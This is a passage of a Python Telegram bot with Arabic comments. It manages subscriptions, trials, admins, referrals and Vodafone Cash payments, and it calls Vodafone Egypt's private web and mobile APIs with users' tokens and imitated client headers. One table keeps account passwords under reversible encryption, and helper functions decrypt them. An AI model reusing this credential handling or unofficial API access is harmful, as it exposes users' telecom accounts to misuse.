                "SELECT * FROM subscriptions WHERE expiry > ? AND status = 'active' ORDER BY expiry",
                (now_cairo().isoformat(),),
            ).fetchall()
        else:
            rows = conn.execute("SELECT * FROM subscriptions ORDER BY expiry").fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  التجربة المجانية (مرتبطة بتليجرام ID حتى لو حذف البوت)
# ==============================================================================
def has_used_trial(telegram_id: int) -> bool:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT 1 FROM trial_users WHERE telegram_id = ?", (telegram_id,)
        ).fetchone()
    return row is not None


def start_trial(telegram_id: int) -> Tuple[bool, str]:
    """تفعيل التجربة المجانية مع حماية ضد الضغط المزدوج المتزامن."""
    start = now_cairo()
    expiry = start + timedelta(hours=TRIAL_HOURS)
    start_iso = start.isoformat()
    exp_iso = expiry.isoformat()
    try:
        with _DBSession() as conn:
            conn.execute(
                "INSERT INTO trial_users (telegram_id, started_at, expiry, used) VALUES (?, ?, ?, 1)",
                (telegram_id, start_iso, exp_iso),
            )
            conn.execute(
                """INSERT OR REPLACE INTO subscriptions
                   (telegram_id, expiry, status, remaining_seconds, plan, started_at, updated_at)
                   VALUES (?, ?, 'active', 0, 'trial', ?, ?)""",
                (telegram_id, exp_iso, start_iso, start_iso),
            )
    except sqlite3.IntegrityError:
        return False, "⚠️ أنت استخدمت التجربة المجانية قبل كده."
    return True, f"🎁 تم تفعيل تجربة مجانية لمدة {TRIAL_HOURS} ساعة."


def list_trials() -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT * FROM trial_users ORDER BY started_at DESC").fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  الحظر
# ==============================================================================
def is_user_banned(telegram_id: int) -> bool:
    with _DBSession() as conn:
        row = conn.execute("SELECT 1 FROM banned_users WHERE telegram_id = ?", (telegram_id,)).fetchone()
    return row is not None


def ban_user(telegram_id: int, reason: str = "") -> None:
    with _DBSession() as conn:
        conn.execute(
            "INSERT OR REPLACE INTO banned_users (telegram_id, reason, banned_at) VALUES (?, ?, ?)",
            (telegram_id, reason, now_cairo().isoformat()),
        )


def unban_user(telegram_id: int) -> None:
    with _DBSession() as conn:
        conn.execute("DELETE FROM banned_users WHERE telegram_id = ?", (telegram_id,))


def list_banned() -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT * FROM banned_users ORDER BY banned_at DESC").fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  الأدمن والصلاحيات
# ==============================================================================
def is_admin(telegram_id: int) -> bool:
    if telegram_id == OWNER_ID:
        return True
    with _DBSession() as conn:
        row = conn.execute("SELECT 1 FROM admins WHERE telegram_id = ?", (telegram_id,)).fetchone()
    return row is not None


def is_owner(telegram_id: int) -> bool:
    return telegram_id == OWNER_ID


def add_admin(telegram_id: int, added_by: int = 0) -> bool:
    if is_admin(telegram_id):
        return False
    now_iso = now_cairo().isoformat()
    with _DBSession() as conn:
        conn.execute(
            "INSERT OR IGNORE INTO admins (telegram_id, added_by, added_at) VALUES (?, ?, ?)",
            (telegram_id, added_by, now_iso),
        )
        conn.execute(
            "INSERT OR REPLACE INTO levels_control (telegram_id, level, note, updated_at) VALUES (?, 'admin', '', ?)",
            (telegram_id, now_iso),
        )
    return True


def remove_admin(telegram_id: int) -> bool:
    if telegram_id == OWNER_ID:
        return False
    with _DBSession() as conn:
        cur = conn.execute("DELETE FROM admins WHERE telegram_id = ?", (telegram_id,))
        conn.execute("DELETE FROM levels_control WHERE telegram_id = ?", (telegram_id,))
        return cur.rowcount > 0


def list_admins() -> List[int]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT telegram_id FROM admins ORDER BY added_at").fetchall()
    result = [r["telegram_id"] for r in rows]
    if OWNER_ID not in result:
        result.insert(0, OWNER_ID)
    return result


def set_level(telegram_id: int, level: str, note: str = "") -> None:
    with _DBSession() as conn:
        conn.execute(
            "INSERT OR REPLACE INTO levels_control (telegram_id, level, note, updated_at) VALUES (?, ?, ?, ?)",
            (telegram_id, level, note, now_cairo().isoformat()),
        )


def get_level(telegram_id: int) -> str:
    if telegram_id == OWNER_ID:
        return "owner"
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT level FROM levels_control WHERE telegram_id = ?", (telegram_id,)
        ).fetchone()
    return row["level"] if row else ("admin" if is_admin(telegram_id) else "user")


def list_levels() -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT * FROM levels_control ORDER BY level, telegram_id").fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  النشاط والإحصائيات
# ==============================================================================
def record_user_activity(telegram_id: int) -> None:
    """يسجّل ظهور المستخدم مرة واحدة فقط في السجل لمنع تضخم قاعدة البيانات."""
    with _DBSession() as conn:
        exists = conn.execute(
            "SELECT 1 FROM activity_log WHERE telegram_id = ? AND action = 'seen' LIMIT 1",
            (telegram_id,),
        ).fetchone()
        if not exists:
            conn.execute(
                "INSERT INTO activity_log (telegram_id, action, details, created_at) VALUES (?, 'seen', '', ?)",
                (telegram_id, now_cairo().isoformat()),
            )


def log_activity(telegram_id: int, action: str, details: str = "") -> None:
    with _DBSession() as conn:
        conn.execute(
            "INSERT INTO activity_log (telegram_id, action, details, created_at) VALUES (?, ?, ?, ?)",
            (telegram_id, action, (details or "")[:1000], now_cairo().isoformat()),
        )


def get_all_user_ids() -> List[int]:
    with _DBSession() as conn:
        rows = conn.execute(
            """SELECT telegram_id FROM (
                   SELECT telegram_id FROM activity_log
                   UNION SELECT telegram_id FROM users
                   UNION SELECT telegram_id FROM saved_numbers
                   UNION SELECT telegram_id FROM trial_users
                   UNION SELECT telegram_id FROM subscriptions
               ) WHERE telegram_id IS NOT NULL AND telegram_id > 0
               ORDER BY telegram_id"""
        ).fetchall()
    return [int(r[0]) for r in rows]


def get_stats() -> Dict[str, int]:
    now_iso = now_cairo().isoformat()
    with _DBSession() as conn:
        def one(sql: str, params: Tuple = ()) -> int:
            try:
                row = conn.execute(sql, params).fetchone()
                return int(row[0]) if row else 0
            except Exception:
                return 0

        total_users = one(
            """SELECT COUNT(*) FROM (
                   SELECT telegram_id FROM activity_log
                   UNION SELECT telegram_id FROM users
                   UNION SELECT telegram_id FROM saved_numbers
                   UNION SELECT telegram_id FROM trial_users
                   UNION SELECT telegram_id FROM subscriptions
               ) WHERE telegram_id IS NOT NULL AND telegram_id > 0"""
        )

        return {
            "total_users": total_users,
            "active_sessions": one("SELECT COUNT(*) FROM users"),
            "saved_numbers": one("SELECT COUNT(*) FROM saved_numbers"),
            "banned": one("SELECT COUNT(*) FROM banned_users"),
            "active_subs": one(
                "SELECT COUNT(*) FROM subscriptions WHERE expiry > ? AND status = 'active'",
                (now_iso,),
            ),
            "trials": one("SELECT COUNT(*) FROM trial_users"),
            "pending_discounts": one(
                "SELECT COUNT(*) FROM scheduled_discounts WHERE status = 'pending'"
            ),
            "fixed_discounts": one("SELECT COUNT(*) FROM fixed_discounts WHERE is_active = 1"),
            "admins": one("SELECT COUNT(*) FROM admins"),
            "pending_payments": one(
                "SELECT COUNT(*) FROM payment_requests WHERE status = 'pending'"
            ),
            "referrals": one("SELECT COUNT(*) FROM referrals"),
        }


def get_user_history(telegram_id: int, limit: int = 15) -> List[Dict[str, Any]]:
    """آخر عمليات المستخدم (من سجل النشاط)."""
    with _DBSession() as conn:
        rows = conn.execute(
            "SELECT action, details, created_at FROM activity_log "
            "WHERE telegram_id = ? AND action != 'seen' ORDER BY id DESC LIMIT ?",
            (telegram_id, limit),
        ).fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  نظام الإحالة (Referral)
# ==============================================================================
REFERRAL_REWARD_DAYS = 3


def save_referral(referred_id: int, referrer_id: int) -> bool:
    """تسجيل إحالة جديدة (مرة واحدة لكل مستخدم)."""
    if referred_id == referrer_id or referred_id <= 0 or referrer_id <= 0:
        return False
    try:
        with _DBSession() as conn:
            conn.execute(
                "INSERT INTO referrals (referred_id, referrer_id, created_at, rewarded) VALUES (?, ?, ?, 0)",
                (referred_id, referrer_id, now_cairo().isoformat()),
            )
        return True
    except sqlite3.IntegrityError:
        return False


def get_pending_referral(referred_id: int) -> Optional[int]:
    """يرجّع ID المُحيل لو فيه إحالة لسه ما اتحققتش."""
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT referrer_id FROM referrals WHERE referred_id = ? AND rewarded = 0",
            (referred_id,),
        ).fetchone()
    return int(row["referrer_id"]) if row else None


def mark_referral_rewarded(referred_id: int) -> None:
    with _DBSession() as conn:
        conn.execute(
            "UPDATE referrals SET rewarded = 1, rewarded_at = ? WHERE referred_id = ?",
            (now_cairo().isoformat(), referred_id),
        )


def get_referral_stats(referrer_id: int) -> Dict[str, int]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT COUNT(*), COALESCE(SUM(CASE WHEN rewarded = 1 THEN 1 ELSE 0 END), 0) "
            "FROM referrals WHERE referrer_id = ?",
            (referrer_id,),
        ).fetchone()
    return {"total": int(row[0] or 0), "rewarded": int(row[1] or 0)}


# ==============================================================================
#  الخصومات المجدولة
# ==============================================================================
def save_scheduled_discount(telegram_id: int, phone: str, offer: Dict[str, Any], scheduled_time: str) -> None:
    with _DBSession() as conn:
        conn.execute(
            """INSERT OR REPLACE INTO scheduled_discounts
               (telegram_id, phone, offer_json, scheduled_time, status, created_at, result)
               VALUES (?, ?, ?, ?, 'pending', ?, '')""",
            (
                telegram_id,
                phone,
                json.dumps(offer, ensure_ascii=False),
                scheduled_time,
                now_cairo().isoformat(),
            ),
        )


def get_pending_discounts() -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute(
            "SELECT * FROM scheduled_discounts WHERE status = 'pending' ORDER BY scheduled_time"
        ).fetchall()
    return [dict(r) for r in rows]


def get_user_scheduled_discount(telegram_id: int, phone: str) -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT * FROM scheduled_discounts WHERE telegram_id = ? AND phone = ?",
            (telegram_id, phone),
        ).fetchone()
    return dict(row) if row else None


def update_discount_status(telegram_id: int, phone: str, status: str, result: str = "") -> None:
    with _DBSession() as conn:
        conn.execute(
            "UPDATE scheduled_discounts SET status = ?, result = ?, executed_at = ? WHERE telegram_id = ? AND phone = ?",
            (status, (result or "")[:500], now_cairo().isoformat(), telegram_id, phone),
        )


def list_scheduled_discounts() -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT * FROM scheduled_discounts ORDER BY created_at DESC").fetchall()
    return [dict(r) for r in rows]


# ==============================================================================
#  الخصومات المثبّتة (أرقام المالك)
# ==============================================================================
def add_fixed_discount(phone: str, password: str, max_executions: int = 2) -> None:
    with _DBSession() as conn:
        conn.execute(
            """INSERT OR REPLACE INTO fixed_discounts
               (phone, password_enc, is_active, execution_count, max_executions, added_at, last_result)
               VALUES (?, ?, 1, 0, ?, ?, '')""",
            (phone, encrypt_password(password), max_executions, now_cairo().isoformat()),
        )


def remove_fixed_discount(phone: str) -> bool:
    with _DBSession() as conn:
        cur = conn.execute("DELETE FROM fixed_discounts WHERE phone = ?", (phone,))
        return cur.rowcount > 0


def toggle_fixed_discount(phone: str) -> bool:
    with _DBSession() as conn:
        row = conn.execute("SELECT is_active FROM fixed_discounts WHERE phone = ?", (phone,)).fetchone()
        if not row:
            return False
        new_state = 0 if row["is_active"] else 1
        conn.execute("UPDATE fixed_discounts SET is_active = ? WHERE phone = ?", (new_state, phone))
        return bool(new_state)


def list_fixed_discounts() -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute("SELECT * FROM fixed_discounts ORDER BY added_at").fetchall()
    result = []
    for r in rows:
        item = dict(r)
        item["password"] = decrypt_password(item.get("password_enc") or "")
        result.append(item)
    return result


def get_fixed_discount(phone: str) -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute("SELECT * FROM fixed_discounts WHERE phone = ?", (phone,)).fetchone()
    if not row:
        return None
    item = dict(row)
    item["password"] = decrypt_password(item.get("password_enc") or "")
    return item


def update_fixed_discount_run(phone: str, success: bool, result: str) -> None:
    safe_res = ("OK: " if success else "FAIL: ") + str(result or "")[:300]
    with _DBSession() as conn:
        conn.execute(
            """UPDATE fixed_discounts
               SET execution_count = execution_count + 1, last_run = ?, last_result = ?,
                   is_active = CASE WHEN execution_count + 1 >= max_executions THEN 0 ELSE is_active END
               WHERE phone = ?""",
            (now_cairo().isoformat(), safe_res, phone),
        )


# ==============================================================================
#  طلبات الدفع (فودافون كاش)
# ==============================================================================
def create_payment_request(telegram_id: int, amount: str, sender: str, method: str = "vodafone_cash") -> int:
    with _DBSession() as conn:
        cur = conn.execute(
            """INSERT INTO payment_requests (telegram_id, amount, sender, method, status, created_at)
               VALUES (?, ?, ?, ?, 'pending', ?)""",
            (telegram_id, str(amount), sender, method, now_cairo().isoformat()),
        )
        return int(cur.lastrowid)


def list_payment_requests(status: str = "pending") -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        if status == "all":
            rows = conn.execute("SELECT * FROM payment_requests ORDER BY created_at DESC").fetchall()
        else:
            rows = conn.execute(
                "SELECT * FROM payment_requests WHERE status = ? ORDER BY created_at DESC", (status,)
            ).fetchall()
    return [dict(r) for r in rows]


def review_payment_request(req_id: int, status: str, admin_id: int, note: str = "") -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute("SELECT * FROM payment_requests WHERE id = ?", (req_id,)).fetchone()
        if not row:
            return None
        conn.execute(
            "UPDATE payment_requests SET status = ?, reviewed_at = ?, reviewed_by = ?, note = ? WHERE id = ?",
            (status, now_cairo().isoformat(), admin_id, note, req_id),
        )
        updated = conn.execute("SELECT * FROM payment_requests WHERE id = ?", (req_id,)).fetchone()
    return dict(updated) if updated else dict(row)


# ==============================================================================
#  سجل البث
# ==============================================================================
def log_broadcast(admin_id: int, message: str, sent_ok: int, sent_fail: int) -> None:
    with _DBSession() as conn:
        conn.execute(
            """INSERT INTO broadcast_history (admin_id, message, sent_ok, sent_fail, created_at)
               VALUES (?, ?, ?, ?, ?)""",
            (admin_id, (message or "")[:2000], sent_ok, sent_fail, now_cairo().isoformat()),
        )


# ==============================================================================
#  القسم 4 (أ) : خدمات فودافون الأساسية
# ==============================================================================
"""
كل الدوال هنا async وبتستخدم async_request (to_thread) مع fallback ذكي بين الويب والموبايل.
"""

VODAFONE_API = "https://mobile.vodafone.com.eg/services/dxl"
VODAFONE_WEB = "https://web.vodafone.com.eg/services/dxl"


def _clean_bearer(token: str) -> str:
    """إزالة بادئة Bearer لو موجودة لمنع تكرارها."""
    return (token or "").replace("Bearer ", "").strip()


# ==============================================================================
#  4.1  معلومات الخط والنقاط والرصيد ولوحة التحكم (محدّثة بالريكوستات الجديدة)
# ==============================================================================
async def get_line_info(token: str, msisdn: str) -> Dict[str, Any]:
    """جلب معلومات الخط (الاسم الحقيقي، Customer ID، Contract ID، الإيميل، المحافظة، تاريخ التسجيل)."""
    jwt_info = extract_jwt_userinfo(token)
    query = f"?@type=userProfile&$.resources[?(@resourceType=='MSISDN')].IDs[0].value={msisdn}"

    # المحاولة الأساسية عبر بوابة الويب المحدّثة
    web_headers = build_web_headers(
        msisdn, token, lang="EN", referer="https://web.vodafone.com.eg/spa/profile"
    )
    status, data, raw = await async_request(
        "GET", f"{VODAFONE_WEB}/sam/serviceAccountManagement/v1/serviceAccount{query}",
        headers=web_headers, timeout=25,
    )

    # fallback تلقائي على سيرفر الموبايل لو الويب رجّع خطأ
    if status != 200 or not isinstance(data, list) or not data:
        mob_headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": msisdn,
                "api-version": "v2",
            },
            fingerprint_msisdn=msisdn,
        )
        status, data, raw = await async_request(
            "GET", f"{VODAFONE_API}/sam/serviceAccountManagement/v1/serviceAccount{query}",
            headers=mob_headers, timeout=25,
        )

    if status != 200 or not isinstance(data, list) or not data:
        if jwt_info.get("full_name") or jwt_info.get("customer_id"):
            return {
                "success": True,
                "full_name": jwt_info.get("full_name", ""),
                "msisdn": msisdn,
                "customer_id": jwt_info.get("customer_id", ""),
                "contract_id": jwt_info.get("contract_id", ""),
                "account_number": jwt_info.get("account_number", ""),
                "email": jwt_info.get("email", ""),
                "address": "",
                "registration_date": "",
                "birth_date": "",
                "gender": "",
                "avatar": "",
                "raw": jwt_info,
            }
        return {"success": False, "message": f"فشل جلب بيانات الخط (كود {status})"}

    user_info = data[0] if isinstance(data[0], dict) else {}
    contacts = user_info.get("contact") if isinstance(user_info.get("contact"), list) else []
    contact = contacts[0] if contacts and isinstance(contacts[0], dict) else {}

    first = str(contact.get("contactFirstName") or "").strip()
    last = str(contact.get("contactLastName") or "").strip()
    profile_name = f"{first} {last}".strip()
    jwt_name = jwt_info.get("full_name", "")
    # نختار الاسم الأكمل (الاسم الأول + الأخير من التوكن لو البروفايل فيه الأول بس)
    full_name = jwt_name if len(jwt_name) > len(profile_name) else (profile_name or jwt_name)

    email = ""
    city = ""
    country = ""
    for cm in contact.get("contactMedium") or []:
        if not isinstance(cm, dict):
            continue
        ch = cm.get("characteristic") or {}
        if isinstance(ch, dict) and ch.get("emailAddress") and not email:
            email = str(ch["emailAddress"]).strip()
        if cm.get("city") and not city:
            city = str(cm["city"]).strip()
        if cm.get("country") and not country:
            country = str(cm["country"]).strip()

    customer_id = jwt_info.get("customer_id", "")
    cust_acc = user_info.get("customerAccount") if isinstance(user_info.get("customerAccount"), dict) else {}
    for id_item in cust_acc.get("IDs") or []:
        if isinstance(id_item, dict) and id_item.get("schemaName") == "CustomerId" and id_item.get("value"):
            customer_id = str(id_item["value"]).strip()
            break

    reg_date = ""
    for ch in user_info.get("characteristics") or []:
        if isinstance(ch, dict) and ch.get("name") == "registrationDate" and ch.get("value"):
            reg_date = str(ch["value"]).strip()
            break

    address = "، ".join(p for p in (city, country) if p)

    birth_date = contact.get("birthDate")
    gender = str(contact.get("gender") or "").strip()
    avatar = ""
    for att in contact.get("attachment") or []:
        if isinstance(att, dict) and att.get("attachmentType") == "ProfileAvatar" and att.get("id"):
            avatar = str(att["id"])
            break

    return {
        "success": True,
        "full_name": full_name,
        "msisdn": msisdn,
        "customer_id": customer_id,
        "contract_id": jwt_info.get("contract_id", ""),
        "account_number": jwt_info.get("account_number", ""),
        "email": email or jwt_info.get("email", ""),
        "address": address,
        "registration_date": reg_date,
        "birth_date": birth_date,
        "gender": gender,
        "avatar": avatar,
        "raw": user_info,
    }


async def get_loyalty_points(token: str, msisdn: str) -> Dict[str, Any]:
    """جلب نقاط فودافون وقيمتها بالجنيه من loyaltyProgramProduct."""
    url = f"{VODAFONE_WEB}/loyaltymng/loyaltyProgramMember/{msisdn}/loyaltyProgramProduct"
    headers = build_web_headers(
        msisdn, token, lang="AR", referer="https://web.vodafone.com.eg/spa/flexHome"
    )
    status, data, raw = await async_request("GET", url, headers=headers, timeout=20)
    if status != 200 or not isinstance(data, list) or not data:
        return {"success": False}

    item = data[0] if isinstance(data[0], dict) else {}
    loyalty_acc = item.get("loyaltyAccount") if isinstance(item.get("loyaltyAccount"), dict) else {}
    l_bal = loyalty_acc.get("loyaltyBalance") if isinstance(loyalty_acc.get("loyaltyBalance"), dict) else {}
    qty = l_bal.get("quantity") if isinstance(l_bal.get("quantity"), dict) else {}
    points = qty.get("balance")

    amount_egp = None
    co_id = ""
    for ch in item.get("characteristics") or []:
        if not isinstance(ch, dict):
            continue
        if ch.get("name") == "AMOUNT" and ch.get("value") is not None:
            amount_egp = ch["value"]
        elif ch.get("name") == "CO-ID" and ch.get("value"):
            co_id = str(ch["value"])

    return {
        "success": True,
        "points": float(points) if isinstance(points, (int, float)) else None,
        "amount_egp": amount_egp,
        "status": str(item.get("productStatus") or ""),
        "account_id": str(loyalty_acc.get("id") or item.get("accountId") or ""),
        "co_id": co_id,
    }


async def get_product_offering_details(token: str, msisdn: str, service_class_code: str) -> Dict[str, Any]:
    """جلب اسم النظام الحقيقي وتفاصيل الباقة (السعر وإجمالي الفليكسات) من كتالوج فودافون."""
    if not service_class_code:
        return {"success": False}

    url = f"{VODAFONE_WEB}/catalog/productOffering/{service_class_code}"
    params = {"@type": "FlexFamily", "category.@referredType": "Consumer"}
    headers = build_web_headers(
        msisdn, token, lang="EN", referer="https://web.vodafone.com.eg/spa/familySharing"
    )
    status, data, raw = await async_request("GET", url, headers=headers, params=params, timeout=20)
    if status != 200 or not isinstance(data, list) or not data:
        return {"success": False}

    item = data[0] if isinstance(data[0], dict) else {}
    name = str(item.get("name") or "").strip()
    spec = item.get("productSpecification") if isinstance(item.get("productSpecification"), dict) else {}
    role_type = str(spec.get("@referredType") or "")

    price = None
    prices = item.get("productOfferingPrice") if isinstance(item.get("productOfferingPrice"), list) else []
    if prices and isinstance(prices[0], dict):
        price = ((prices[0].get("price") or {}).get("taxIncludedAmount") or {}).get("value")

    chars: Dict[str, str] = {}
    for ch in item.get("characteristic") or []:
        if isinstance(ch, dict) and ch.get("name"):
            chars[str(ch["name"])] = str(ch.get("value") or "")

    return {
        "success": True,
        "id": str(item.get("id") or service_class_code),
        "name": name,
        "price": price,
        "flex_quota": chars.get("FlexQuota", ""),
        "family_count": chars.get("FamilyCount", ""),
        "role_type": role_type,
        "raw": item,
    }


async def get_flex_profile(token: str, msisdn: str) -> Dict[str, Any]:
    """
    [ريكوست 3] بروفايل الفليكس الكامل (FlexProfile):
    بيرجّع كل الباقات/العروض مع الحصة الكلية والمستهلكة والمتبقية وتاريخ الانتهاء.
    """
    url = f"{VODAFONE_WEB}/pim/product"
    params = {"relatedParty.id": msisdn, "@type": "FlexProfile"}
    web_headers = build_web_headers(
        msisdn, token, lang="EN", referer="https://web.vodafone.com.eg/spa/flexHome"
    )
    status, data, raw = await async_request(
        "GET", url, headers=web_headers, params=params, timeout=25
    )

    # fallback على سيرفر الموبايل
    if status != 200 or not isinstance(data, list):
        mob_headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": msisdn,
                "api-host": "ProductInventoryManagementHost",
                "useCase": "FlexProfile",
                "api-version": "v2",
            },
            fingerprint_msisdn=msisdn,
        )
        status, data, raw = await async_request(
            "GET", f"{VODAFONE_API}/pim/product",
            headers=mob_headers, params=params, timeout=25,
        )

    if status != 200 or not isinstance(data, list):
        return {"success": False, "message": f"فشل جلب بروفايل الفليكس (كود {status})"}

    items: List[Dict[str, Any]] = []
    for prod in data:
        if not isinstance(prod, dict):
            continue
        po = prod.get("productOffering") if isinstance(prod.get("productOffering"), dict) else {}
        pid = str(prod.get("id") or po.get("id") or "")
        name = str(po.get("name") or po.get("id") or pid or "باقة فليكس")
        p_status = str(prod.get("status") or "")

        for term in prod.get("productTerm") or []:
            if not isinstance(term, dict):
                continue
            quota = term.get("quota") if isinstance(term.get("quota"), dict) else {}
            valid = term.get("validFor") if isinstance(term.get("validFor"), dict) else {}
            total = quota.get("total")
            consumed = quota.get("consumed")
            remaining = quota.get("amount")
            percent = None
            try:
                if isinstance(consumed, (int, float)) and isinstance(total, (int, float)) and total:
                    percent = float(consumed) / float(total) * 100.0
                elif isinstance(remaining, (int, float)) and isinstance(total, (int, float)) and total:
                    percent = (1 - float(remaining) / float(total)) * 100.0
            except Exception:
                percent = None

            items.append(
                {
                    "id": pid,
                    "name": name,
                    "status": p_status,
                    "term_name": str(term.get("name") or ""),
                    "remaining": remaining,
                    "consumed": consumed,
                    "total": total,
                    "units": str(quota.get("units") or ""),
                    "end_date": format_ts_to_date(valid.get("endDateTime")),
                    "percent": percent,
                }
            )

    return {"success": True, "items": items, "raw": data}


async def get_balance_details(
    token: str, msisdn: str, days: int = 30, limit: int = 30
) -> Dict[str, Any]:
    """
    [ريكوست 6] تفاصيل الرصيد (BalanceDetails):
    حركة الرصيد والشحن والخصم والاسترجاع خلال آخر (days) يوم.
    """
    end_date = now_cairo()
    start_date = end_date - timedelta(days=max(1, int(days)))
    end_ts = int(end_date.timestamp() * 1000)
    start_ts = int(start_date.timestamp() * 1000)
    params = {
        "@type": "BalanceDetails",
        "relatedParty.id": msisdn,
        "validFor.startDateTime": start_ts,
        "validFor.endDateTime": end_ts,
        "until": end_ts,
        "limit": max(1, min(int(limit), 100)),
    }
    web_headers = build_web_headers(
        msisdn,
        token,
        lang="AR",
        referer="https://web.vodafone.com.eg/spa/balanceDetails",
        extra={"api_id": "WEB", "useCase": "creditCardHistory"},
    )
    status, data, raw = await async_request(
        "GET", f"{VODAFONE_WEB}/usagemng/usage",
        headers=web_headers, params=params, timeout=25,
    )

    if status != 200 or not isinstance(data, list):
        mob_headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": msisdn,
                "api-host": "usageConsumptionHost",
                "useCase": "BalanceDetails",
                "api-version": "v2",
            },
            fingerprint_msisdn=msisdn,
        )
        status, data, raw = await async_request(
            "GET", f"{VODAFONE_API}/usagemng/usage",
            headers=mob_headers, params=params, timeout=25,
        )

    if status in (401, 403):
        return {
            "success": False,
            "message": "⚠️ تفاصيل الرصيد بتحتاج تأكيد OTP من فودافون (كود 401/403).",
        }
    if status == 200 and isinstance(data, dict):
        for key in ("usage", "data", "items", "entries", "balanceDetails"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if status != 200 or not isinstance(data, list):
        return {"success": False, "message": f"فشل جلب تفاصيل الرصيد (كود {status})"}

    entries: List[Dict[str, Any]] = []
    total_in = 0.0
    total_out = 0.0

    def _as_amount(value: Any) -> Optional[float]:
        if value is None or isinstance(value, bool):
            return None
        if isinstance(value, (int, float)):
            return float(value)
        try:
            cleaned = str(value).replace(",", "").strip()
            return float(cleaned) if cleaned else None
        except Exception:
            return None

    for item in data:
        if not isinstance(item, dict):
            continue
        desc = clean_html_text(
            item.get("description") or item.get("name") or item.get("usageType") or ""
        ) or "عملية"
        op_type = str(item.get("type") or item.get("usageType") or "")
        date_str = format_ts_to_date(
            item.get("date") or item.get("validFor") or item.get("usageDate")
        )

        amount = None
        rated = item.get("ratedProductUsage") if isinstance(item.get("ratedProductUsage"), list) else []
        if rated and isinstance(rated[0], dict):
            amount = rated[0].get("taxIncludedRatingAmount")
            if amount is None:
                amount = rated[0].get("ratingAmount")
        if amount is None:
            amount = item.get("amount")
        if amount is None and isinstance(item.get("price"), dict):
            amount = ((item["price"].get("taxIncludedAmount") or {}).get("value"))

        chars: Dict[str, str] = {}
        for ch in item.get("usageCharacteristic") or []:
            if isinstance(ch, dict) and ch.get("name") and ch.get("value") is not None:
                chars[str(ch["name"])] = str(ch["value"])
        for ch in item.get("characteristic") or []:
            if isinstance(ch, dict) and ch.get("name") and ch.get("value") is not None:
                chars.setdefault(str(ch["name"]), str(ch["value"]))

        if amount is None:
            for key in ("Amount", "amount", "ChargeAmount", "Value", "value"):
                if key in chars:
                    amount = chars[key]
                    break

        signed = _as_amount(amount)
        if signed is not None:
            if signed >= 0:
                total_in += abs(signed)
            else:
                total_out += abs(signed)

        entries.append(
            {
                "name": desc,
                "date": date_str,
                "type": op_type,
                "amount": abs(signed) if signed is not None else None,
                "signed_amount": signed,
                "category": chars.get("CategoryName", "") or chars.get("category", ""),
                "refundable": chars.get("RefundableFlag", "N") in ("Y", "y", "true", "True"),
            }
        )

    return {
        "success": True,
        "entries": entries[: max(1, int(limit))],
        "total_in": round(total_in, 2),
        "total_out": round(total_out, 2),
        "net": round(total_in - total_out, 2),
        "days": days,
        "raw": data,
    }


async def update_digital_profile(
    token: str,
    msisdn: str,
    *,
    first_name: str,
    last_name: str,
    email: str,
    birth_ts: Optional[int] = None,
    gender: str = "",
    avatar_id: str = "",
    city_id: int = 11,
) -> Dict[str, Any]:
    """
    [ريكوست 7] تحديث الملف الرقمي (updateDigitalProfile):
    الاسم / الإيميل / تاريخ الميلاد / النوع / الصورة الرمزية.
    """
    if not email or not re.match(r"^[^@\s]+@[^@\s]+\.[^@\s]+$", email.strip()):
        return {"success": False, "message": "❌ الإيميل غير صحيح."}

    contact: Dict[str, Any] = {
        "contactMedium": [
            {"characteristic": {"emailAddress": email.strip()}, "cityId": city_id}
        ],
        "attachment": [
            {"id": avatar_id or "avatar-icon-1", "attachmentType": "ProfileAvatar"}
        ],
        "contactFirstName": (first_name or "").strip() or "Customer",
        "contactLastName": (last_name or "").strip() or "-",
        "gender": (gender or "Male").strip() or "Male",
    }
    if birth_ts:
        contact["birthDate"] = int(birth_ts)

    payload = {
        "@type": "updateDigitalProfile",
        "contact": [contact],
        "resources": [{"resourceType": "MSISDN", "IDs": [{"value": msisdn}]}],
        "characteristics": [{"name": "emailBox", "value": "Y"}],
    }

    web_headers = build_web_headers(
        msisdn, token, lang="EN", referer="https://web.vodafone.com.eg/spa/profile"
    )
    status, data, raw = await async_request(
        "PATCH",
        f"{VODAFONE_WEB}/sam/serviceAccountManagement/v1/serviceAccount",
        headers=web_headers, json_body=payload, timeout=30,
    )

    if status not in (200, 201, 202, 204):
        mob_headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": msisdn,
                "api-version": "v2",
            },
            fingerprint_msisdn=msisdn,
        )
        status, data, raw = await async_request(
            "PATCH",
            f"{VODAFONE_API}/sam/serviceAccountManagement/v1/serviceAccount",
            headers=mob_headers, json_body=payload, timeout=30,
        )

    if status in (200, 201, 202, 204):
        return {"success": True, "message": "✅ تم تحديث بياناتك الشخصية بنجاح 🎉", "raw": data}

    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or "")
    return {"success": False, "message": f"❌ فشل التحديث (كود {status}) {reason[:120]}"}


async def get_balance_flex(token: str, msisdn: str) -> Dict[str, Any]:
    """
